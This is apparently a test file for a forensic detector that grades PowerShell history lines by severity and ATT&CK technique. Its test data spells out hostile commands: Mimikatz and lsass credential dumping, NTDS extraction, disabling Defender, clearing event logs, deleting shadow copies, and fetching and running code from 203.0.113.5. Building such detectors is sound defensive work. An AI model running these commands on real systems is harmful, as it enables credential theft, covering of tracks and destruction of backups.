import { describe, it, expect } from "vitest";
import {
  isPsHistoryFile,
  isPsHistoryRow,
  psHistoryGrade,
  psHistoryRowGrade,
} from "../../src/analysis/psConsoleHistory.js";

// #4220: a command typed in a PowerShell console, graded like the same command in a transcript.
describe("isPsHistoryFile", () => {
  it.each([
    "ConsoleHost_history.txt",
    "0001_ConsoleHost_history.txt",
    "0001_jdoe_ConsoleHost_history.txt",
    "C:\\Users\\jdoe\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\consolehost_history.txt ",
  ])("accepts %s", (name) => expect(isPsHistoryFile(name)).toBe(true));

  it.each(["", "jdoe.bash_history", "0002_root.zsh_history", "notes.txt", "ConsoleHost_history.txt.bak"])(
    "refuses %j",
    (name) => expect(isPsHistoryFile(name)).toBe(false),
  );
});

describe("psHistoryGrade", () => {
  it.each([
    "Invoke-Mimikatz -DumpCreds",
    "procdump.exe -accepteula -ma lsass.exe C:\\Temp\\out.bin",
    "rundll32 C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Temp\\out.bin full",
    "Set-MpPreference -DisableRealtimeMonitoring $true; Invoke-Mimikatz",
    "wevtutil cl Security; procdump -ma lsass.exe",
    // The label comes from its own rule here, not from the credential-dump marker.
    "nxc smb 192.0.2.10 -u helper1 --ntds",
    "nxc smb 192.0.2.10 -u helper1 --ntds; wevtutil cl Security",
  ])("is High and keeps the credential-dumping label: %s", (line) => {
    const g = psHistoryGrade(line);
    expect(g.severity).toBe("High");
    expect(g.mitre).toContain("T1003");
    expect(g.mitre).toContain("T1059.001");
  });

  it.each([
    ["wevtutil cl Security", "T1070.001"],
    ["vssadmin delete shadows /all /quiet", "T1490"],
    ["wbadmin delete catalog -quiet", "T1490"],
    ["fsutil usn deletejournal /D C:", "T1070"],
  ])("is High without a credential-dumping label: %s", (line, technique) => {
    const g = psHistoryGrade(line);
    expect(g.severity).toBe("High");
    expect(g.mitre.some((id) => id.startsWith(technique))).toBe(true);
    expect(g.mitre).not.toContain("T1003");
  });

  it.each([
    "(New-Object Net.WebClient).DownloadFile('http://203.0.113.5/a.bin','C:\\Temp\\a.bin')",
    "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')",
    "certutil -urlcache -split -f http://203.0.113.5/a.bin a.bin",
    "bitsadmin /transfer job1 http://203.0.113.5/a.bin C:\\Temp\\a.bin",
    "net user helper1 Example-Word-1 /add",
  ])("is Medium: %s", (line) => expect(psHistoryGrade(line).severity).toBe("Medium"));

  it.each([
    "whoami /all",
    "git add .",
    "git commit -m 'update build'",
    "pip install -e /srv/app/src",
    "docker compose up -d",
    "cd C:\\src\\add",
    "net use",
    "npm run build",
    "Get-ADUser -Filter *",
    "",
  ])("stays Info: %j", (line) => expect(psHistoryGrade(line).severity).toBe("Info"));

  it("labels a discovery command and does not raise it", () => {
    expect(psHistoryGrade("whoami /all").mitre).toContain("T1033");
  });
});

describe("isPsHistoryRow", () => {
  const OS_PATH =
    "C:\\Users\\jdoe\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt";
  it("knows the row by its artifact, or by the file it was read from", () => {
    expect(isPsHistoryRow({ Line: "net use" }, "Windows.System.Powershell.PSReadline")).toBe(true);
    expect(isPsHistoryRow({ Line: "net use", OSPath: OS_PATH }, "")).toBe(true);
    expect(isPsHistoryRow({ Line: "net use", FullPath: OS_PATH }, "Custom.Lines")).toBe(true);
  });
  it("needs a typed line, and leaves lines of other files alone", () => {
    expect(isPsHistoryRow({ OSPath: OS_PATH }, "Windows.System.Powershell.PSReadline/Upload")).toBe(false);
    expect(isPsHistoryRow({ Line: "net use", OSPath: "C:\\Temp\\notes.txt" }, "Custom.Lines")).toBe(false);
    expect(isPsHistoryRow({ Line: "ls", OSPath: "/root/.bash_history" }, "Linux.Sys.BashHistory")).toBe(
      false,
    );
    expect(psHistoryRowGrade({ Line: "Invoke-Mimikatz", OSPath: "C:\\Temp\\notes.txt" }, "")).toBeNull();
  });
});
